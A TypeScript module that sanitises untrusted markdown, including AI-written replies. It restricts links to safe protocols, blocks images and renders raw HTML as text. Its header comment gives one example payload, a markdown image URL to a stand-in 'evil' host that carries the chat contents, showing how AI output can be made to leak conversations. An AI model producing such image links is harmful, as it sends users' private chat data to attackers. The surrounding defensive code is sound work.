/**
 * Link and HTML policy for markdown written by the model, by customers or
 * pulled from knowledge sources. All of it is untrusted.
 *
 * - Links: absolute http(s), mailto and tel only. javascript:, data:,
 *   relative and protocol-relative URLs are refused.
 * - Images: never loaded (a remote image is a request the page makes on the
 *   attacker's behalf, e.g. `![](https://evil/?q=<chat>)`).
 * - Raw HTML: shown as literal text, never parsed.
 *
 * Same link rules as the embeddable widget (`apps/web/widget/src/markdown.ts`).
 */

const SAFE_LINK_PROTOCOLS = new Set(["http:", "https:", "mailto:", "tel:"]);

/** The absolute href to render, or null when the link must stay plain text. */
export function safeHref(raw: unknown): string | null {
  if (typeof raw !== "string") return null;
  try {
    // `new URL` without a base throws on relative and protocol-relative URLs.
    const url = new URL(raw.trim());
    return SAFE_LINK_PROTOCOLS.has(url.protocol) ? url.href : null;
  } catch {
    return null;
  }
}

interface MdastNode {
  type: string;
  value?: string;
  children?: MdastNode[];
}

const htmlToText = (node: MdastNode) => {
  if (node.type === "html") node.type = "text";
  node.children?.forEach(htmlToText);
};

const softBreaks = (node: MdastNode) => {
  if (!node.children) return;
  node.children = node.children.flatMap((child) => {
    if (child.type !== "text" || !child.value?.includes("\n")) {
      softBreaks(child);
      return [child];
    }
    return child.value
      .split("\n")
      .flatMap((value, i) =>
        i === 0
          ? [{ type: "text", value }]
          : [{ type: "break" }, { type: "text", value }],
      );
  });
};

/**
 * Remark plugin: a single newline is a line break, as replies are written
 * (and as WhatsApp shows them). Code keeps its own node types and is untouched.
 */
export function remarkSoftBreaks() {
  return (tree: MdastNode) => {
    softBreaks(tree);
  };
}

/** Remark plugin: raw HTML (block or inline) becomes a text node, so it shows as typed. */
export function remarkHtmlAsText() {
  return (tree: MdastNode) => {
    htmlToText(tree);
  };
}
